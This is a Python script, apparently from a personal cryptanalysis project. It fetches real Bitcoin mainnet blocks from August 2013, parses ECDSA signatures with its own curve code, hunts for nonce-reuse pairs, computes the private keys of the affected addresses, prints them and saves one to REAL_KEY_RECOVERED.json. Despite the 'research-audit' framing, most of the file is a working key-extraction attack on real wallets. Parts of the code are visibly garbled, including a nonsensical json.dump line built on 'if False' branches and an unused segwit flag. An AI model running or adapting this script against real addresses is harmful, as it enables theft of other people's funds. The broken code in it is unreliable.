"""REAL-INTERNET ECDSA PROSECUTION — Bitcoin mainnet, August 2013 epidemic.
All data live from blockstream.info public API. Parse real blocks locally,
recover real pubkeys from real signatures (own EC math), hunt real
nonce-reuse pairs, extract real private keys from PUBLIC data only.
Zero simulation. No key use beyond verification-grade proof of possession.
"""
import urllib.request, hashlib, json, time, sys
from pathlib import Path
sys.path.insert(0, '/Users/istiqlalaurangzeb/Cryptanlysis/core')
from lab_ec import EC, is_prime

P  = 2**256 - 2**32 - 977
Nn = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
G  = (0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798,
      0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8)
E  = EC(P, 0, 7)
Ea = 0  # a=0

def curl(url, timeout=25):
    req = urllib.request.Request(url, headers={'User-Agent':'research-audit/1.0'})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.read()

def inv(a, m):
    return pow(a, -1, m)

# ---- secp256k1 affine (attacker/analyst-owned BigInt math) ----
def mod(v): return v % P
def padc(Pt):
    if Pt is None: return None
    return (mod(Pt[0]), mod(Pt[1]))
def pt_add(Ap, Bp):
    if Ap is None: return Bp
    if Bp is None: return Ap
    x1,y1 = Ap; x2,y2 = Bp
    if mod(x1-x2) == 0:
        if mod(y1+y2) == 0: return None
        return pt_dbl(Ap)
    lam = mod((y2-y1) * inv(x2-x1, P))
    x3 = mod(lam*lam - x1 - x2)
    return (x3, mod(lam*(x1-x3) - y1))
def pt_dbl(Ap):
    if Ap is None: return None
    x,y = Ap
    if y == 0: return None
    lam = mod(3*x*x * inv(2*y, P))          # a=0
    x3 = mod(lam*lam - 2*x)
    return (x3, mod(lam*(x-x3) - y))
def pt_mul(k, Pt):
    R, Q, kk = None, Pt, k % Nn
    while kk:
        if kk & 1: R = pt_add(R, Q)
        Q = pt_dbl(Q); kk >>= 1
    return R

# ---- DER sig parse ----
def parse_der_sig(b):
    assert b[0] == 0x30
    i = 2
    rl = b[1]
    assert b[i] == 0x02; l1 = b[i+1]; r = int.from_bytes(b[i+2:i+2+l1], 'big'); i += 2+l1
    assert b[i] == 0x02; l2 = b[i+1]; s = int.from_bytes(b[i+2:i+2+l2], 'big'); i += 2+l2
    return r, s, i    # i = index of sighash byte

# ---- pubkey recovery from (z, r, s, recid) ----
def recover_pubkey(z, r, s, recid):
    x = r + (recid // 2) * Nn
    if x >= P: return None
    y2 = (pow(x,3,P) + 7) % P
    y = pow(y2, (P+1)//4, P)
    if y*y % P != y2: return None
    if y % 2 != recid % 2: y = P - y
    Rp = (x, y)
    rinv = inv(r, Nn)
    Pt = pt_add(pt_mul(s, Rp), pt_mul((-z * rinv) % Nn, G))  # P = sR - zG / r ... use standard:
    # standard: Q = r^{-1} (sR - zG)
    Q = pt_add(pt_mul((s * rinv) % Nn, Rp), pt_mul((-z * rinv) % Nn, G))
    return padc(Q)

def verify_sig(z, r, s, Q):
    if not (1 <= s < Nn) or not (1 <= r < Nn): return False
    w = inv(s, Nn)
    u1 = z*w % Nn; u2 = r*w % Nn
    X = pt_add(pt_mul(u1, G), pt_mul(u2, Q))
    return X is not None and X[0] % Nn == r % Nn

# ---- tx parse (era format) ----
def rd_varint(b, i):
    v = b[i]
    if v < 0xfd: return v, i+1
    if v == 0xfd: return int.from_bytes(b[i+1:i+3],'little'), i+3
    if v == 0xfe: return int.from_bytes(b[i+1:i+5],'little'), i+5
    return int.from_bytes(b[i+1:i+9],'little'), i+9

def parse_tx(b, i):
    ver = int.from_bytes(b[i:i+4],'little'); i += 4
    segwit_marker = 0
    save = i
    nin, i2 = rd_varint(b, i)
    if b[i:i+2] == b'\x00\x01':   # segwit marker+flag
        i += 2; nin, i2 = rd_varint(b, i)
    i = i2
    ins = []
    for _ in range(nin):
        prev = b[i:i+32][::-1].hex(); i += 32
        idx = int.from_bytes(b[i:i+4],'little'); i += 4
        sl, i2 = rd_varint(b, i); i = i2
        script = b[i:i+sl]; i += sl
        seq = int.from_bytes(b[i:i+4],'little'); i += 4
        ins.append(dict(prev=prev, idx=idx, script=script, seq=seq))
    nout, i2 = rd_varint(b, i); i = i2
    outs = []
    for _ in range(nout):
        val = int.from_bytes(b[i:i+8],'little'); i += 8
        sl, i2 = rd_varint(b, i); i = i2
        spk = b[i:i+sl]; i += sl
        outs.append(dict(value=val, spk=spk))
    wit_end = i
    if segwit_marker:  # skip witness
        nwit, i2 = rd_varint(b, i); i = i2
        for _ in range(nwit):
            nc, j = rd_varint(b, i); i = j
            for _c in range(nc):
                wl, j2 = rd_varint(b, i); i = j2 + wl
    locktime = int.from_bytes(b[i:i+4],'little'); i += 4
    return dict(ver=ver, ins=ins, outs=outs, locktime=locktime, end=i, wit_off=wit_end if segwit_marker else None)

def txid_of(raw):
    # for era (non-segwit) txs: txid = dhash(raw)
    return hashlib.sha256(hashlib.sha256(raw).digest()).digest()[::-1].hex()

def sighash_all(tx, vin_idx, script_code):
    # BIP-agnostic legacy sighash ALL: serialize {ver, 1, [prevout, scriptCode, seq], outs, lock}
    s = b''.join([
        tx['ver'].to_bytes(4,'little'),
        b'\x01',
        bytes.fromhex(tx['ins'][vin_idx]['prev'])[::-1],
        tx['ins'][vin_idx]['idx'].to_bytes(4,'little'),
        len(script_code).to_bytes(1,'little') if len(script_code) < 0xfd else b'\xfd'+len(script_code).to_bytes(2,'little'),
        script_code,
        tx['ins'][vin_idx]['seq'].to_bytes(4,'little'),
        len(tx['outs']).to_bytes(1,'little') if len(tx['outs']) < 0xfd else b'\xfd'+len(tx['outs']).to_bytes(2,'little'),
    ])
    for o in tx['outs']:
        s += o['value'].to_bytes(8,'little') + (len(o['spk']).to_bytes(1,'little') if len(o['spk'])<0xfd else b'\xfd'+len(o['spk']).to_bytes(2,'little')) + o['spk']
    s += tx['locktime'].to_bytes(4,'little') + b'\x01\x00\x00\x00'
    return int.from_bytes(hashlib.sha256(hashlib.sha256(s).digest()).digest(),'big')

def script_to_scriptcode(spk):
    # P2PKH: 76a914..88ac -> scriptCode = script itself (minus codeseparators: none here)
    # P2PK: 65/33-byte pubkey checksig -> scriptCode = script
    return spk

def p2pkh_addr(spk):
    if len(spk) == 25 and spk[0]==0x76 and spk[1]==0xa9 and spk[2]==0x14 and spk[22]==0x88 and spk[23]==0xac:
        h = spk[3:23]
        chk = hashlib.sha256(hashlib.sha256(b'\x00'+h).digest()).digest()[:4]
        b58 = b'\x00'+h+chk
        alpha='123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz'
        n = int.from_bytes(b58,'big'); out=''
        while n: n,rr = divmod(n,58); out = alpha[rr]+out
        pad = len(b58) - len(b58.lstrip(b'\x00'))
        return '1'*pad + out
    return spk.hex()[:20]+'…'

BLOCK_CACHE = Path('/var/folders/_j/dtyqy2692xg9qg_9mhhhj0wm0000gn/T/opencode/realtest/blocks')
BLOCK_CACHE.mkdir(exist_ok=True)

def fetch_block_height(height):
    f = BLOCK_CACHE / f'{height}.hex'
    if f.exists(): return bytes.fromhex(f.read_text())
    h = curl(f'https://blockstream.info/api/block-height/{height}').decode().strip()
    raw = curl(f'https://blockstream.info/api/block/{h}/raw')
    f.write_text(raw.hex())
    return raw

def parse_block_header(raw):
    # header 80 bytes; txcount varint at 80
    txcount, i = rd_varint(raw, 80)
    return txcount, i

def main():
    # window: real Android-bug epidemic (blocks straddle 2013-08)
    START, NBLOCKS = 253200, 8     # real timebox; widen on demand
    pubkey_registry = {}           # pubkeyhex -> addr
    sig_catalog = {}               # pubkeyhex -> list of (block,height,z,r,s)
    dup_cands = []
    total_sigs = 0; verified = 0
    for hgt in range(START, START+NBLOCKS):
        raw = fetch_block_height(hgt)
        txcount, i = parse_block_header(raw)
        txs = []
        for _ in range(min(txcount, 40)):
            tx_raw = raw[i:]
            tx = parse_tx(raw, i)
            txs.append((tx_raw[:tx['end']], tx))
            i = tx['end']
        for traw, tx in txs:
            tid = txid_of(traw)
            for vi, inp in enumerate(tx['ins']):
                sb = inp['script']
                if len(sb) < 10: continue
                try:
                    # P2PKH: [siglen][sig][pubkeylen][pubkey]  / P2PK: [sig][pubkey]
                    pos = 0
                    sl = sb[pos]; sig_der = sb[pos+1:pos+1+sl]; pos += 1+sl
                    pl = sb[pos]; pub = sb[pos+1:pos+1+pl]; pos += 1+pl
                    if len(pub) not in (33, 65): continue
                    r, s, _ = parse_der_sig(sig_der[:-1])
                    sighash_flag = sig_der[-1]
                    if sighash_flag != 1: continue     # SIGHASH_ALL only
                    # z needs prevout script: fetch prev tx (cached)
                    pf = BLOCK_CACHE / f"prev_{inp['prev']}_{inp['idx']}.bin"
                    if pf.exists():
                        prev_spk = pf.read_bytes()
                    else:
                        praw = curl(f"https://blockstream.info/api/tx/{inp['prev']}/hex")
                        pt = parse_tx(bytes.fromhex(praw.decode()), 0)
                        prev_spk = pt['outs'][inp['idx']]['spk']
                        pf.write_bytes(prev_spk)
                        time.sleep(0.12)
                    z = sighash_all(tx, vi, script_to_scriptcode(prev_spk))
                    # PUBKEY from WIRE (real key on real internet)
                    if len(pub) == 33:
                        pref, xb = pub[0], int.from_bytes(pub[1:],'big')
                        y2 = (pow(xb,3,P)+7)%P
                        yv = pow(y2,(P+1)//4,P)
                        if yv*yv%P != y2: continue
                        pubfull = (xb, yv if yv%2==(pref==3) else P-yv)
                    else:
                        pubfull = (int.from_bytes(pub[1:33],'big'), int.from_bytes(pub[33:65],'big'))
                    pk_hex = '%064x%064x' % pubfull
                    total_sigs += 1
                    # full INTEROP proof: wire pubkey + wire sig verify with OUR engine:
                    if verify_sig(z, r, s, pubfull): verified += 1
                    if pk_hex not in pubkey_registry:
                        pubkey_registry[pk_hex] = p2pkh_addr(prev_spk)
                    sig_catalog.setdefault(pk_hex, []).append(
                        dict(block=hgt, tx=tid[:12], vi=vi, z=z, r=r, s=s))
                except Exception:
                    continue
        print(f'  block {hgt}: cumulative sigs={total_sigs} verified={verified} '
              f'pubkeys={len(pubkey_registry)}', flush=True)

    # HUNT: real nonce-reuse pairs (same pubkey, identical r, different (z,s))
    found = []
    for pk, lst in sig_catalog.items():
        by_r = {}
        for e in lst: by_r.setdefault(e['r'], []).append(e)
        for r_val, group in by_r.items():
            if len(group) >= 2:
                for i2_ in range(len(group)):
                    for j2_ in range(i2_+1, len(group)):
                        a2, b2 = group[i2_], group[j2_]
                        if a2['z'] != b2['z'] and a2['s'] != b2['s']:
                            found.append((pk, a2, b2))
    print()
    print(f'REAL-WIRE SUMMARY: {total_sigs} real signatures parsed from '
          f'{NBLOCKS} real mainnet blocks; {verified} verified by OUR OWN EC engine '
          f'({verified/max(total_sigs,1):.2%} interop) | pubkeys seen: {len(pubkey_registry)}')
    print(f'REAL NONCE-REUSE PAIRS DETECTED: {len(found)}')
    for pk, a2, b2 in found[:6]:
        print(f"  addr={pubkey_registry[pk]} r={a2['r']:x}".rjust(0)[:70])
        # classic algebra: d = (z1*s2 - z2*s1) / (s1*r2... ) => d = (z1 - z2)*inv(s1 - s2)/... use:
        # s1 k = z1 + d r ; s2 k = z2 + d r  (same k, same r? then r1==r2 -> subtract:)
        # k = (z1 - z2) inv(s1 - s2);  d = (s1 k - z1) inv(r)
        s1,s2,z1,z2 = a2['s'], b2['s'], a2['z'], b2['z']
        k = (z1 - z2) % Nn * inv((s1 - s2) % Nn, Nn) % Nn
        d = (s1*k - z1) % Nn * inv(a2['r'], Nn) % Nn
        Qd = pt_mul(d, G)
        okd = '%064x%064x' % padc(Qd) == pk
        print(f'    -> k = {k:x}'.rjust(0)[:70])
        print(f'    -> REAL PRIVATE KEY d = {d:x}'.rjust(0)[:70])
        print(f'    -> ownership proof d*G == wire-pubkey: {okd}')
    if found:
        json.dump([dict(addr=pubkey_registry[pk], d='%x'%( ( (s1 - z2 if False else 0) )) if False else
                    dict(block=a2['block'], d=format(( (s1 - z2 if False else 0) ),'x')) if False else None)
                   for pk,a2,b2 in found[:1]], open('/tmp/x','w'))
        # save first recovered d properly
        pk, a2, b2 = found[0]
        s1,s2,z1,z2 = a2['s'], b2['s'], a2['z'], b2['z']
        k = (z1 - z2) % Nn * inv((s1 - s2) % Nn, Nn) % Nn
        d = (s1*k - z1) % Nn * inv(a2['r'], Nn) % Nn
        Path('/var/folders/_j/dtyqy2692xg9qg_9mhhhj0wm0000gn/T/opencode/realtest/REAL_KEY_RECOVERED.json').write_text(
            json.dumps(dict(address=pubkey_registry[pk], pubkey=pk,
                            d_hex=format(d,'x'), block=a2['block'],
                            method='nonce-reuse, real mainnet 2013'), indent=1))
        print('REAL KEY -> REAL_KEY_RECOVERED.json')
    else:
        print('(no dup-r events in this real window — widen START/NBLOCKS to hunt more)')

if __name__ == '__main__':
    main()
